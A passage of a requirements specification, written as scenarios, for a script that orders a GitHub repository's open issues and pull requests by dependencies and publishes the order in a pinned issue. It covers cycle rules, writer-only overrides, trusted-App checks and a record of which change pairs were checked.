  `Depends on #9`, and nothing else links #120 or #9
- **THEN** #120 gains no edge after #9, the order holds neither issue, so
  neither body gets a block, and the order's issue lists `#120 after #9`
  as not counted, opened by `zed`

#### Scenario: A blocked-by relation counts by who opened the blocked item

- **WHEN** a writer opened #14, `zed`, without write access, opened #16,
  and a writer recorded both as blocked by #11
- **THEN** #14 comes after #11, #16 gains no edge after #11, and the
  order's issue lists `#16 after #11` as not counted, opened by `zed`

#### Scenario: A trusted App's issue sets an edge

- **WHEN** the workflow's `SEQUENCER_TRUSTED_APPS` setting lists `octo-agent`, and
  `octo-agent[bot]` opens issue #130, and #130's body holds the line `Depends on #9`
- **THEN** #130 comes after #9, and the order holds both

#### Scenario: A citation set by an outside author's title is not counted

- **WHEN** `zed`, without write access, opens #121, whose change adds a
  requirement titled as a sentence in #82's `tasks.md`
- **THEN** #82 does not come after #121, and the order's issue lists that
  edge as not counted, opened by `zed`

### Requirement: The order's issue lists at most 10 entries of each listing for an item no writer opened

Where no writer opened an item, these listings for it are capped: the
edges not counted that it sets, on its line if the order holds it, else
in the list of edges not counted; its changes listed as not checked; its
changes listed as checked by no model step; and the files in common that
its own merge wait names. Each SHALL hold at most 10 entries, in the
order its text or diff names them, then `and <n> more` when any are left
out.

#### Scenario: An outside author's pull request lists 10 of its links

- **WHEN** `zed`, without write access, opens pull request #140, whose
  body holds the line `Depends on #1, #2, #3`, and so on up to `#12`
- **THEN** #140's line lists as not counted its edges after #1 through
  #10, opened by `zed`, followed by `and 2 more`

#### Scenario: An outside author's issue lists 10 of its links

- **WHEN** `zed`, without write access, opens issue #141, whose body
  holds the line `Depends on #1, #2, #3`, and so on up to `#15`, and
  nothing else links #141
- **THEN** the order does not hold #141, and the list of edges not
  counted lists its edges after #1 through #10, opened by `zed`,
  followed by `and 5 more`

#### Scenario: An outside author's item with two links lists both

- **WHEN** `zed`, without write access, opens issue #142, whose body
  holds the line `Depends on #9 and octo/lib#7`, and nothing else links
  #142
- **THEN** the list of edges not counted lists #142's edge after #9 and
  its link to `octo/lib#7`, opened by `zed`, and no `and <n> more`

#### Scenario: An outside author's pull request names 10 of its changes

- **WHEN** `zed`, without write access, opens #143, which adds 3,000
  new changes, `import-0001` to `import-3000`
- **THEN** the order's issue names, after the line `Build dependencies of
  these changes' code were not checked: no writer opened their pull
  requests.`, #143's changes `import-0001` through `import-0010`,
  followed by `and 2990 more`

### Requirement: Pull requests that change the same files merge one after another

Where two open pull requests change a file in common, the later of them in
the order SHALL get a merge wait on the earlier, with a reason naming the
files in common, when a writer opened the earlier. A merge wait SHALL move neither pull request in the order
and count in no reviewer's ranking. The later pull request's block SHALL
ask for its base branch to be merged into it once the earlier merges,
and never for a rebase.

#### Scenario: Overlapping pull requests get a merge wait

- **WHEN** #30 and #33 both change `src/claims.py`, #30 was opened
  earlier, #33's base branch is `main`, and no edge connects them
- **THEN** #33 stays after #30, where the order they were opened in placed it, and #33's
  block says `` merges after #30: both change `src/claims.py`; once #30
  merges, merge `main` into this one ``

#### Scenario: An outside author's pull request sets no merge wait

- **WHEN** `zed`, without write access, opens #31 changing `README.md`,
  and #33, opened later by a writer, also changes it
- **THEN** #33's block names no merge wait on #31

#### Scenario: A merge wait counts in no reviewer's ranking

- **WHEN** #28 and #30 both await a reviewer, one item comes after #28 through
  an edge, none comes after #30 through an edge, and #33 and #35 have merge
  waits on #30
- **THEN** the order's issue names #28 as that reviewer's next review

### Requirement: Two changes to one requirement are reported

Where two open changes modify, remove or rename one requirement of the same
capability, and belong to different pull requests that writers opened, the
order SHALL report the pair, unless one change's `Builds on:` lines lead to
the other: they name it, or they name other changes whose lines, followed as
far as they go, name it. The report SHALL move neither pull request, since a
person decides which goes second.

#### Scenario: Two changes that modify one requirement are reported

- **WHEN** #82's and #90's changes both modify *Retries back off*, which the
  default branch's specs hold, writers opened both pull requests, #82 the
  earlier, and nothing else connects them
- **THEN** #90 stays after #82, and #90's block says
  `` this and #82 both change the requirement `Retries back off`; whichever
  is archived second needs a `Builds on:` line naming the other ``
- **AND** `order` and `order --json` give that sentence for #90, and
  #82's block does not report the pair

#### Scenario: A Builds on line replaces the report

- **WHEN** #82's and #90's changes both modify *Retries back off*, and
  #82's `proposal.md` has a `Builds on:` line naming #90
- **THEN** #82 comes after #90, with the reason `after #90: builds on it`,
  and neither one's line or block reports the pair

#### Scenario: Another edge does not stop the report

- **WHEN** #82's and #90's changes both modify *Retries back off*, no
  `Builds on:` lines lead from either to the other, and #90 comes
  after #82 through another edge: a `Depends on` line, a citation, a stacked
  base branch or a code edge
- **THEN** #90's block gives that edge's reason and also reports the pair

#### Scenario: A chain of Builds on lines stops the report

- **WHEN** #82's, #90's and #95's changes all modify *Retries back off*,
  #90's only `Builds on:` line names #82, and #95's only one names #90
- **THEN** the order reports no pair among the three

#### Scenario: A chain counts only through writers' open pull requests

- **WHEN** #82's and #95's changes both modify *Retries back off*, #95's
  only `Builds on:` line names #90, and #90's only one names #82, but #90 is
  closed or merged, or `zed`, without write access, opened it
- **THEN** #95's block reports its pair with #82, since `Builds on:` lines are
  read only in open pull requests that writers opened

#### Scenario: One title in two capabilities is not one requirement

- **WHEN** #82's change modifies *Retries back off* in the capability
  `claims`, and #90's modifies a requirement of that title in `uploads`
- **THEN** neither one's block reports the pair

#### Scenario: An outside author's change is in no reported pair

- **WHEN** `zed`, without write access, opens #121, whose change modifies
  *Retries back off*, as #82's change does
- **THEN** neither one's block reports the pair, since no writer opened #121

### Requirement: A reported pair has one entry, on the later pull request

Where *Two changes to one requirement are reported* reports changes of two
pull requests, the later pull request in the order SHALL have one entry for
the other, in its block. The entry SHALL name the other pull request and,
in alphabetical order of title, each requirement that both changes modify,
remove or rename, and say that whichever change is archived second needs
a `Builds on:` line naming the other change, in the words that
requirement's first scenario gives.

#### Scenario: One entry names every requirement both changes touch

- **WHEN** #82's change modifies *Retries back off* and removes *Claims
  expire*, #90's modifies *Retries back off* and renames *Claims expire* to *Claims
  lapse*, and
  the order reports the two and places #82 before #90
- **THEN** #90's block has one entry for #82, which says `` both change the
  requirements `Claims expire` and `Retries back off` ``, giving the
  renamed one its old title

### Requirement: Items no rule orders keep the order they were opened in

Among the items that come after no unplaced item through an edge, the one
opened earliest SHALL go next, and a cycle SHALL count as one item opened when its
earliest-opened member was.

#### Scenario: Two unrelated items are placed by when they were opened

- **WHEN** no edge connects #20 and #17, and GitHub's creation time for
  #20 is the earlier
- **THEN** #20 comes before #17, and neither block gives a reason for that
  place

#### Scenario: Two items opened at the same time are placed by number

- **WHEN** no edge connects #20 and #17, and GitHub gives both the same
  creation time
- **THEN** #17 comes before #20

#### Scenario: A cycle is placed by its earliest-opened member

- **WHEN** #40 and #44 form a cycle, #42 is connected to neither, and the
  three were opened in number order
- **THEN** the cycle comes before #42, placed as if opened when #40 was

### Requirement: A cycle's members share one place

The order SHALL place a cycle's members together at one place, and each
item that comes after any member after all of them.

#### Scenario: Two changes that cite each other are ordered by when they were opened

- **WHEN** #82's change cites a requirement #85's adds, and #85's cites one
  #82's adds, #82 was opened earlier, no writer has commented an override,
  and a publish runs
- **THEN** either order would break one pair, so the order places #82,
  opened earlier, then #85, at one place, marked
  `ordered by fewest broken rules since <time>`, and #82's reason says
  `` before #85, though it cites #85's `<requirement>` ``
- **AND** #91, which cites #85, comes after both

### Requirement: A cycle's mark says how and since when it is ordered

Each member's line SHALL be marked `ordered by <how> since <time>`, with
the minute of the first publish that listed the cycle, or with no `since
<time>` before any has. `<how>` is `override` where a writer's comment
overrides the order, else `rules except citations, then age` for more than
20 members, else `fewest broken rules`. A cycle is the same one while it
has the same members.

#### Scenario: A cycle that gains a member gets a new time

- **WHEN** the publish at 2026-11-24 09:00 UTC first listed the cycle of
  #82 and #85, and the publish at 10:00 UTC that day is the first to find
  #88 in it
- **THEN** the 10:00 publish marks the cycle of #82, #85 and #88
  `ordered by fewest broken rules since 2026-11-24 10:00 UTC`

#### Scenario: A cycle whose edges change keeps its time

- **WHEN** the publish at 2026-11-24 09:00 UTC first listed the cycle of
  #82, #85 and #88, and by the publish at 10:00 UTC a new edge between
  them has changed which order breaks the fewest pairs
- **THEN** the 10:00 publish places them in the new order, still marked
  `since 2026-11-24 09:00 UTC`

#### Scenario: A cycle keeps its time when a member's line holds reasons

- **WHEN** the order's issue holds an order that an earlier version of
  the script published, with reasons on its lines, so #82's line holds
  first the cycle's mark, `ordered by fewest broken rules since
  2026-11-24 09:00 UTC`, then `before #85, though it depends on #85`
- **AND** a publish runs with #82 and #85 still the cycle's members
- **THEN** that publish reads the cycle's time from that line as it does
  from a line with no reason, and marks the cycle
  `since 2026-11-24 09:00 UTC`

#### Scenario: A cycle not yet published has no time

- **WHEN** `order` runs before any publish has listed the cycle of #82 and
  #85
- **THEN** it prints the cycle as `ordered by fewest broken rules`, with
  no time

### Requirement: A cycle's mark names the other members by number

On a cycle member's line and in its block, the cycle's mark SHALL open
`in a cycle with`, then the cycle's other members by number, lowest
first. Naming them in the cycle's order would change the mark, and so
edit the member's body, whenever two of the others swap places.

#### Scenario: A member's body is not edited when two other members of its cycle swap places

- **WHEN** #82 depends on #85 and on #88, and each of those depends on
  #82, so the three form a cycle placed #82, #85, #88
- **AND** #85 then gains `Depends on #88`, which places it after #88
- **THEN** the next publish does not edit #82's body, and #82's block
  and its line in the order's issue still say
  `in a cycle with #85 and #88`

### Requirement: A member placed against an edge says so

A member of a cycle placed before another, though an edge puts it after
that one, SHALL say so in its reason.

#### Scenario: A reason names the edge the order breaks

- **WHEN** the order places #82 before #85 in a cycle, though #82 depends
  on #85
- **THEN** #82's reason says `before #85, though it depends on #85`

### Requirement: A cycle's members break the fewest rules

The script SHALL choose the order of a cycle's members by these tests, in
turn, each applied only to the orders still tied:

1. where an override counts, the member it names comes first;
2. the fewest pairs are broken through an edge that is not a citation;
3. the fewest pairs are broken;
4. the earliest opened comes first, then the earliest opened of the rest,
   and so on.

#### Scenario: A loop of three citations breaks one pair

- **WHEN** #82, #85 and #88 were opened in that order, and #82's change
  cites #85's, #85's cites #88's, and #88's cites #82's
- **THEN** the order places #82, then #88, then #85, breaking one pair
  where the order they were opened in breaks two

#### Scenario: Two citations are broken to keep one explicit link

- **WHEN** #82, #85 and #88 were opened in that order, #82's change builds
  on #88's, #88's cites both #82's and #85's, and #85's cites #82's
- **THEN** the order places #85, then #88, then #82, breaking two pairs
  through citations, where the order they were opened in breaks one
  through the `Builds on:` line

#### Scenario: Several citations of one change break one pair

- **WHEN** #82's change cites three requirements #85's adds, #85's cites
  one #82's adds, and #82 was opened earlier
- **THEN** the order places #82, then #85

#### Scenario: The rest of an overridden cycle breaks the fewest pairs

- **WHEN** #82, #85 and #88 were opened in that order, #82 depends on #85,
  #85 on #88, and #88 on #82, and a writer's `#88 first` counts
- **THEN** the order places #88, then #85, then #82

### Requirement: Citations do not order a cycle of more than 20 members

The script SHALL order a cycle of more than 20 members by these rules,
instead of those in *A cycle's members break the fewest rules*:

1. after any member an override puts first, the rest are placed as if they
   were the order's only items and their citations were no edges;
2. those that the edges left join in a cycle, whatever its size, go
   earliest opened first.

#### Scenario: More than 20 members that depend on each other go by age

- **WHEN** 21 pull requests each depend on the one opened next, and the
  last on the first
- **THEN** the order places them earliest opened first, each marked
  `ordered by rules except citations, then age`
- **AND** 20 such pull requests are placed the earliest opened first, then
  the rest latest opened first, each marked `ordered by fewest broken
  rules`

#### Scenario: More than 20 members keep a link that age would break

- **WHEN** pull requests #1 to #21 were opened in number order, each one's
  change cites the next one's, and #21's cites #1's
- **AND** three edges are not citations: #1's change builds on #2's, #2
  depends on #3, and #3 depends on #2
- **THEN** the order places #2, #3, #1, then #4 to #21 in number order
- **AND** once a writer's `#3 first` counts, it places #3, #2, #1, then #4
  to #21 in number order

### Requirement: A cycle override is read from the order's issue

A run SHALL read a comment on the order's issue as an override when a
writer posted it from their own account, not as an App, in a later UTC
minute than the cycle's `since` time, starting with `#<n> first`, naming
one of the cycle's members; of several such comments, the latest counts.
The reason of the member it names SHALL end `chosen at <link to the
comment>`.

#### Scenario: A writer's comment moves the member it names to the front

- **WHEN** the changes of #82, #85 and #88, opened in that order, each cite
  a requirement of the other two, so that every order breaks three pairs,
  and a writer comments `#88 first` on the order's issue in a later minute
  than the cycle's `since` time
- **THEN** the next run that orders, `order` included, places #88, then
  #82, then #85, and #88's reason ends `chosen at <link to the comment>`

#### Scenario: The latest comment wins, judged against the first time

- **WHEN** the cycle of #82 and #85 was first listed at 2026-11-24 09:00
  UTC, and after that a writer comments `#85 first`, and later another
  writer comments `#82 first`
- **THEN** #82 comes first, and the cycle is marked
  `ordered by override since 2026-11-24 09:00 UTC`

#### Scenario: A comment from someone without write access overrides nothing

- **WHEN** a person without write access comments `#85 first` after the
  cycle of #82 and #85 was listed
- **THEN** the cycle keeps the order it had

#### Scenario: A comment on an item's thread overrides nothing

- **WHEN** a writer comments `#85 first` on #82's thread,
  not on the order's issue
- **THEN** no run fetches it, and the cycle keeps the order it had

#### Scenario: A comment older than the cycle overrides nothing

- **WHEN** a writer commented `#85 first` on the order's
  issue before the cycle of #85 and #90 was listed
- **THEN** that comment changes nothing in the cycle's order

#### Scenario: A comment an App posts overrides nothing

- **WHEN** the workflow's `SEQUENCER_TRUSTED_APPS` setting lists `octo-agent`, and
  `octo-agent[bot]` posts `#85 first` on the order's issue
- **THEN** the cycle keeps the order it had, since an override counts only
  from a writer's own account, never from an App's

### Requirement: The model step orders changes whose code calls each other's code

A change whose code will call code another open change adds SHALL come after
that change, as the model step finds. To help it, the script SHALL print,
for each pair of changes, the
backticked names that both changes'
`tasks.md` files hold. The script SHALL refuse the whole edges file,
publishing none of its edges and counting none of its pairs as checked,
when an edge has no reason or joins two changes `pairs` does not pair,
or `changes` lacks the hash of a change in `pairs`.

#### Scenario: The script points the model step at shared names

- **WHEN** #82's `tasks.md` adds a function `claim_item()`, and #90's
  `tasks.md` calls `claim_item()`
- **THEN** the script prints `claim_item()` as a name both #82 and #90's
  tasks hold

#### Scenario: A model-step edge with no reason is refused

- **WHEN** the model step's edges include `octo/app claim-retries` after
  `octo/app add-claims-table` with an empty reason
- **THEN** the script publishes none of that file's edges, counts none of
  its pairs as checked, and says which edge it refused

### Requirement: The order's issue records which pairs were checked

The order's issue SHALL record the model step's results in three lists:
`legend:`, one line for each change that is in a pair: key, `<owner>/<repo>`, name,
full hash and pull request as `#<number>`; `code edges:`, one row
`X>Y <reason>` per code edge, X coming after Y; and `unchecked:`. A run
SHALL read as unchecked every pair any `unchecked:` row covers, in either
row form, and
every other pair of listed changes as checked, with only the edges
`code edges:` gives.

#### Scenario: The record lists only edges and unchecked pairs

- **WHEN** the model step checked every pair of `add-claims-table`,
  `sequencer-ranks` and `claim-audit-log` except `claim-audit-log` with
  `sequencer-ranks`, finding only that `sequencer-ranks` calls
  `claim_item()` from `add-claims-table`, `claim-retries` has opened since, and
  keys `a3` and `a4` left with their merged changes
- **THEN** the record reads, in the repository `octo/app`, where #82,
  #85, #88 and #95 hold the four changes, with each change's full hash in
  place of `<hash>`:
  ```
  legend:
  a1 octo/app add-claims-table <hash> #82
  a2 octo/app sequencer-ranks <hash> #85
  a5 octo/app claim-audit-log <hash> #88
  a6 octo/app claim-retries <hash> #95
  code edges:
  a2>a1 calls claim_item()
  unchecked:
  a5: a2
  a6 *
  ```

#### Scenario: Rows not in their shortest form are read by their pairs

- **WHEN** `unchecked:` holds the rows `a1 *` and `a6: a1 a5`, over `a1`,
  `a2`, `a3`, `a5` and `a6`
- **THEN** a run counts every pair holding `a1`, and `a6` with `a5`, as
  unchecked, and rewrites the rows as `a1 *` and `a6: a5`

### Requirement: Each change's unchecked pairs take the shorter of two row forms

The script SHALL choose all-but rows from the highest key down. A change
gets one when it is shorter than a list naming all the change's
partners: the changes, keyed lower or higher, it shares an unchecked
pair with, less those whose pair a higher change's all-but row covers.
Then each unchecked pair no all-but row covers SHALL be named in the
list of its higher-keyed change; a change with nothing to list has no
list.

#### Scenario: A list names several changes

- **WHEN** every pair of `a1`, `a2`, `a3`, `a5` and `a6` is checked but
  `a5` with `a1` and with `a3`
- **THEN** `unchecked:` holds the one row `a5: a1 a3`, shorter than
  `a5 * -a2 -a6`

#### Scenario: An all-but row names several changes

- **WHEN** every pair of `a0`, `a1`, `a2`, `a3`, `a5`, `a6` and `a7` is
  checked but `a7` with `a2`, `a3`, `a5` and `a6`
- **THEN** `unchecked:` holds the one row `a7 * -a0 -a1`, shorter than
  `a7: a2 a3 a5 a6`

#### Scenario: A list wins a tie

- **WHEN** every pair of `a0`, `a1`, `a2`, `a5`, `a6` and `a7` is checked
  but `a7` with `a2`, `a5` and `a6`
- **THEN** `unchecked:` holds the row `a7: a2 a5 a6`, not the row
  `a7 * -a0 -a1` of the same length

#### Scenario: A pair an all-but row covers is not listed again

- **WHEN** `a1` is revised, and of the pairs among `a2`, `a5`, `a6` and
  `a7`, only `a6` with `a5` is unchecked
- **THEN** `unchecked:` holds the rows `a1 *` and `a6: a5`, and no list
  names `a1`

### Requirement: The record of checked pairs is inert text

The record SHALL sit in a code fence longer than any run of backticks in
it, and each name and reason in it SHALL have its line breaks written as
spaces.

#### Scenario: A reason holding a marker stays in its row

- **WHEN** the model step's reason for `a2>a1` holds a line break and then
  `<!-- sequencer:end -->`
- **THEN** the record writes that reason on the row `a2>a1`, the line break
  as a space, and the order's block ends only at the script's own end
  marker

### Requirement: A checked pair is kept while both its changes are unchanged

Each run SHALL give a new change a key in the record's legend, give a
revised change its new hash, drop every code edge it is in and count its
pairs as unchecked, and remove a change in no pair, as a merged one is,
with its edges. `publish` SHALL then take each pair of an edges file whose
two hashes match the legend, counting it as checked: its code edges
SHALL become the file's, none if it gives none. `publish` then writes
`unchecked:` from the pairs still unchecked.

#### Scenario: A run with no model keeps an unchanged code edge

- **WHEN** a session's model step recorded #90 after #82 for calling its
  code, and a CI run with no credential recomputes the order after #77
  merges, with #82 and #90's change files unchanged
- **THEN** the edge stays, and the order counts code dependencies between
  #82 and #90 as checked

#### Scenario: A code edge goes when a change is revised

- **WHEN** the repository holds only #82's and #90's changes, so theirs
  is the only pair, a run counted it checked with a code edge, and a push
  then revises #90's `tasks.md`, one of the files its hash covers
- **AND** the next run, of any kind, makes no check of the pair, as when
  its API call fails
- **THEN** that run drops the code edge between #82 and #90, counts the
  pair as unchecked, and its order says `Build dependencies between
  changes' code were not checked.`

#### Scenario: A pair checked with no edge stays checked

- **WHEN** the model step checked #82 and #95 and found no edge, and a
  later run finds both changes' files unchanged
- **THEN** that run counts the pair as checked, and does not list it as
  unchecked

#### Scenario: An all-but row becomes a list as its pairs get checked

- **WHEN** the record lists `a1`, `a2`, `a5` and `a6` with the one row
  `a6 *`, and an edges file checks `a6` with `a1`, finding no edge
- **THEN** the row becomes `a6 * -a1`, shorter than `a6: a2 a5`
- **AND** when a later edges file checks `a6` with `a2`, finding no edge,
  the row becomes `a6: a5`, shorter than `a6 * -a1 -a2`

#### Scenario: A merged change leaves the record

- **WHEN** the record lists `a2` with the rows `a2>a1 calls claim_item()`
  and `a5: a2`, and `a2`'s pull request merges
- **THEN** the next run removes `a2` from the legend and both rows

#### Scenario: An unrelated change keeps a file's edges

- **WHEN** the model step checked #82 and #90 and found #90 after #82, and
  before `publish` runs, issue #120 gains a comment, #95's change is
  revised and #77 merges
- **THEN** `publish` takes the edge between #82 and #90, and drops each
  pair the file gives that holds #95's or #77's change

### Requirement: A pair split from one pull request is unchecked

A run SHALL count as unchecked every pair whose two changes the record's
legend maps to the same pull request, because no model step checks two
changes of one pull request (Terms: *A pair of changes*).

#### Scenario: A pair split from one pull request is unchecked

- **WHEN** the legend gives `a1` and `a2` the pull request #10, and a push
  moves `a2`'s change, unchanged, into #12
- **THEN** the next run counts the pair of `a1` and `a2` as unchecked

### Requirement: A full order's issue keeps the last order, marked out of date

The order's issue SHALL count as full where its new body, with the line
`This order is out of date: the order's issue is full.` added just below
`# Order`, would pass GitHub's 65,536 characters, so every published
order leaves room for that line. On a full order's issue the script SHALL leave the
last published order in place, record included, and add that line. It
SHALL edit no item's body, call no model, and remove the issue's label
`sequencer: check code` if it has one.

#### Scenario: Too many open items leave the last order marked out of date

- **WHEN** 320 open items would make the order's issue's body hold 65,500
  characters, so 65,554 with the out-of-date line and its line break
- **THEN** the order's issue keeps the last published order, record
  included, with the line `This order is out of date: the order's issue
  is full.` just below `# Order`; no item's block changes; the label
  `sequencer: check code` is removed; and the script makes no model call

### Requirement: A full order's issue with no order to keep is left as it is

Where the order's issue is full, as the previous requirement defines,
and its body holds no order to keep, the script SHALL edit no body and, as the previous requirement says,
SHALL call no model and remove the label `sequencer: check code`, and the script's output SHALL say that the order's issue is full.

#### Scenario: A full order's issue with no order publishes nothing

- **WHEN** the order's issue holds no published order yet, and 320 open
  items would make its body hold 65,500 characters, so 65,554 with the
  out-of-date line and its line break
- **THEN** the script edits no body, makes no model call, removes the
  label `sequencer: check code` from the order's issue, and its output
  says that the order's issue is full

### Requirement: The order says plainly what it did not check

The order's issue SHALL say `Build dependencies between changes' code were
not checked.` when some pair of changes exists and none counts as
checked. When only some count as checked, it SHALL say `Build
dependencies between these changes' code were not checked:`, then a
line per `unchecked:` row in the record of checked pairs, as the
scenario *A partly checked order names the unchecked pairs* shows.

#### Scenario: A partly checked order names the unchecked pairs

- **WHEN** the record's `unchecked:` holds three rows: one pairing #91's
  change `claim-webhooks` with every change but #80's and carrying a
  ` failed` mark, `a5 * -a0 failed 2026-11-29`; one pairing #101's
  `claim-export` with #85's and #88's changes, `a7: a2 a3`; and one
  pairing #104's `claim-import` with every change, `a9 *`
- **THEN** the order's issue says `Build dependencies between these
  changes' code were not checked:`, followed by the lines
  ``- #91 `claim-webhooks`: with every other change but #80``,
  ``- #101 `claim-export`: with #85 and #88`` and
  ``- #104 `claim-import`: with every other change``, no line showing
  the ` failed` mark

### Requirement: The order names the changes whose code no model step checks

The order's issue SHALL name each change whose pull request no writer
opened, after the line `Build dependencies of these changes' code were
not checked: no writer opened their pull requests.`, one line per change
giving its pull request and name, since such a change is in no pair.

#### Scenario: An outside author's change is named as unchecked

- **WHEN** `zed`, without write access, opens #121, which holds the
  change `claim-audit-log`
- **THEN** the order's issue says `Build dependencies of these changes'
  code were not checked: no writer opened their pull requests.`,
  followed by the line ``- #121 `claim-audit-log` ``

### Requirement: Without an open change, the order says requirements were not checked

Where no open change exists, the order's issue's only statement about
requirements SHALL be `Dependencies between requirements were not
checked: no open OpenSpec change.`, whether the CLI is missing, too old
or current.

#### Scenario: A repository without OpenSpec says requirements were not checked

- **WHEN** no open change exists in a repository whose pull requests
  change overlapping files
- **THEN** the order comes from explicit links and overlapping files, and
  its issue says `Dependencies between requirements were not checked: no
  open OpenSpec change.`

### Requirement: The same inputs give the same order whoever runs the script

Given the same repository state, the same record of checked pairs, the
same OpenSpec CLI version and the same minute of publishing, the script
SHALL produce byte-identical order text, whoever runs it, wherever, apart
from what follows from a read or edit its token could not make, or from a
fallback it applied because the order's issue named it; the order's issue
names each such difference.

#### Scenario: A session and CI agree

- **WHEN** an agent's session and the CI workflow run the script on the
  same repository state and record of checked pairs, with the same
  OpenSpec CLI version, in the same minute
- **THEN** both produce the same text for the order's issue and every block

### Requirement: A refused read with no fallback publishes nothing

Where GitHub refuses a read the order needs, and no requirement gives that
read a fallback, the script SHALL publish or print no order, and say which
read failed.

#### Scenario: A refused read with no fallback publishes nothing

- **WHEN** GitHub refuses the script's read of #96's changed files
- **THEN** the script edits nothing and says the read of #96's changed
  files failed

### Requirement: The whole order lives in one issue's body

The script SHALL keep the whole order in the body of the order's issue, an
open issue labelled `sequencer`, and nothing of it in a comment. Where the
default branch holds no `.github/workflows/sequencer.yml`, the order's
issue SHALL be the one such issue, created by a writer when none is
open. Two or more SHALL stop the publish. A single one SHALL be used only
when a writer opened it; otherwise the script SHALL publish nothing and
name the issue and its author.

#### Scenario: The first publish creates the order's issue

- **WHEN** the script publishes in a repository with no workflow file and
  no open issue labelled `sequencer`
- **THEN** it opens one, labelled `sequencer`, whose body holds the order

#### Scenario: The order is never posted as a comment

- **WHEN** the script publishes an order
- **THEN** it posts no comment on any issue or pull request, and the order
  is in the order's issue body

#### Scenario: Two order issues stop the publish

- **WHEN** a repository has no workflow file, and two open issues are
  labelled `sequencer`
- **THEN** the script edits nothing and names both issues

#### Scenario: An order issue opened without write access is refused

- **WHEN** a repository has no workflow file, and the one open issue
  labelled `sequencer` was opened by an account without write access to
  the repository
- **THEN** the script reads no override from its comments and no stored
  code edge from its body, edits nothing, and names the issue, its author
  and that its author is not a writer

#### Scenario: No order issue is created that would be refused

- **WHEN** a repository has no workflow file and no open issue labelled
  `sequencer`, and the script runs in a session of `zed`, a user without
  write access
- **THEN** it opens no issue, publishes nothing, and says that a writer
  must open the order's issue

### Requirement: The workflow pins the order's issue

Where the default branch holds `.github/workflows/sequencer.yml`, the
order's issue SHALL be the issue its top-level `env:` entry
`SEQUENCER_ORDER_ISSUE` names, while open and labelled `sequencer`. The
script SHALL read stored code edges, cycle times and overrides only from
it, and ignore every other issue labelled `sequencer`, naming each in the
order's issue. With no such issue, as when the entry is missing or names a
closed issue, it SHALL publish nothing and say to run `setup-ci --force`.

#### Scenario: A labelled issue another workflow opened is ignored

- **WHEN** the workflow pins #200, and `github-actions[bot]`, running
  another workflow that files user input, opens #210, labelled
  `sequencer`, whose body holds the order's markers and a stored code edge
- **THEN** the script publishes in #200, reads nothing from #210, and the
  order's issue names #210 as an issue labelled `sequencer` that it ignored

#### Scenario: A closed pinned issue publishes nothing

- **WHEN** the workflow pins #200, which is closed, and #210 is open and
  labelled `sequencer`
- **THEN** the script edits nothing, reads nothing from #210, and says
  to run `setup-ci --force`

#### Scenario: A workflow with no pinned issue publishes nothing

- **WHEN** the default branch's workflow file has no
  `SEQUENCER_ORDER_ISSUE` entry
- **THEN** the script edits nothing and says to run `setup-ci --force`

### Requirement: setup-ci runs only as a writer

`setup-ci` SHALL first check that it runs as a writer: a person with
write access, or an App in the `SEQUENCER_TRUSTED_APPS` setting of the default
branch's workflow, whatever the App's own access. Otherwise it SHALL exit
non-zero, changing no issue or workflow. It SHALL tell a refused person
that they lack write access, and a refused App that a person with write
access must run `setup-ci`, since no workflow on the default branch
trusts that App.

#### Scenario: setup-ci refuses a user without write access

- **WHEN** `zed`, a user without write access, runs `setup-ci`
- **THEN** it opens no issue, writes no workflow, exits non-zero, and says
  that `zed` has no write access to the repository

#### Scenario: An App cannot run setup-ci first

- **WHEN** the default branch holds no `.github/workflows/sequencer.yml`,
  and an agent runs `setup-ci` as `octo-agent[bot]`, whose App is
  installed on the repository with write access
- **THEN** it opens no issue, writes no workflow, exits non-zero, and says
  that a person with write access must run `setup-ci`

#### Scenario: A trusted App reruns setup-ci

- **WHEN** the default branch's workflow lists `octo-agent` in
  `SEQUENCER_TRUSTED_APPS`, and an agent runs `setup-ci --force` as
  `octo-agent[bot]`
- **THEN** it passes the writer check and writes the newer workflow

### Requirement: setup-ci pins the order's issue

`setup-ci` SHALL write into the workflow's `SEQUENCER_ORDER_ISSUE` entry
the issue the default branch's workflow pins, while that issue is open
and labelled `sequencer`. Failing that, it SHALL pin the only open issue
labelled `sequencer` when a writer opened it. Otherwise, as when none is
open, more than one is, or a non-writer opened the one that is, it SHALL
create the order's issue, labelled and holding the order's markers and
`# Order` heading, before writing the workflow.

#### Scenario: --force keeps the pinned issue

- **WHEN** the default branch's workflow pins #200, which is open and
  labelled `sequencer`,
  `github-actions[bot]` has opened #210 with the same label, and
  `setup-ci --force` runs
- **THEN** the workflow it writes still holds `SEQUENCER_ORDER_ISSUE: 200`,
  and it opens no issue

#### Scenario: setup-ci creates and pins the order's issue

- **WHEN** `setup-ci` runs as a writer in a repository with no open issue
  labelled `sequencer`
- **THEN** it opens #200, labelled `sequencer` and holding the order's
  markers and heading, and the workflow it writes holds
  `SEQUENCER_ORDER_ISSUE: 200`

#### Scenario: setup-ci pins the only labelled issue a writer opened

- **WHEN** no workflow pins an issue, and the only open issue labelled
  `sequencer` is #150, which a writer opened
- **THEN** the workflow `setup-ci` writes holds `SEQUENCER_ORDER_ISSUE: 150`,
  and it opens no issue

#### Scenario: setup-ci does not pin an issue a non-writer opened

- **WHEN** no workflow pins an issue, and the only open issue labelled
  `sequencer` is #150, which `zed`, without write access, opened
- **THEN** `setup-ci` opens #200 as the order's issue, and the workflow it
  writes holds `SEQUENCER_ORDER_ISSUE: 200`

### Requirement: An App in a session without the workflow is told to run setup-ci

Where the default branch holds no `.github/workflows/sequencer.yml` and the
script runs as a GitHub App's bot account, it SHALL say, beside whatever
it publishes, that the App is not trusted, since the trusted Apps are
listed only in the workflow file, so the issues and pull requests
it opens set no edges or ties and it cannot create the order's issue, and suggest that a person with write
access run `setup-ci`.

#### Scenario: A session's untrusted App is told to run setup-ci

- **WHEN** a repository has no workflow file, and an agent runs `publish`
  as `octo-agent[bot]`
- **THEN** the script says that `octo-agent` is not trusted, so its issues
  and pull requests set no edges or ties and it cannot create the order's issue, and suggests that a
  person with write access run `setup-ci`

### Requirement: Broken markers in the order's issue stop the run

A marker line is a whole line, outside code fences, that is exactly
`<!-- sequencer:begin -->` or `<!-- sequencer:end -->`. Where the order's
issue holds marker lines but not exactly one begin line followed by one
end line, the script SHALL
publish nothing and say so, since the order's issue holds the stored code
edges and cycle marks that later runs read back. It SHALL do the same where
the order's issue has no markers and its body ends inside an unclosed code
fence.

#### Scenario: An order issue with broken markers stops the run

- **WHEN** a writer's edit leaves the order's issue with two
  `<!-- sequencer:begin -->` lines
- **THEN** the script edits nothing and says the order's issue's markers
  do not match

#### Scenario: An order issue ending inside a code fence stops the run

- **WHEN** the order's issue has no markers and its body ends inside a
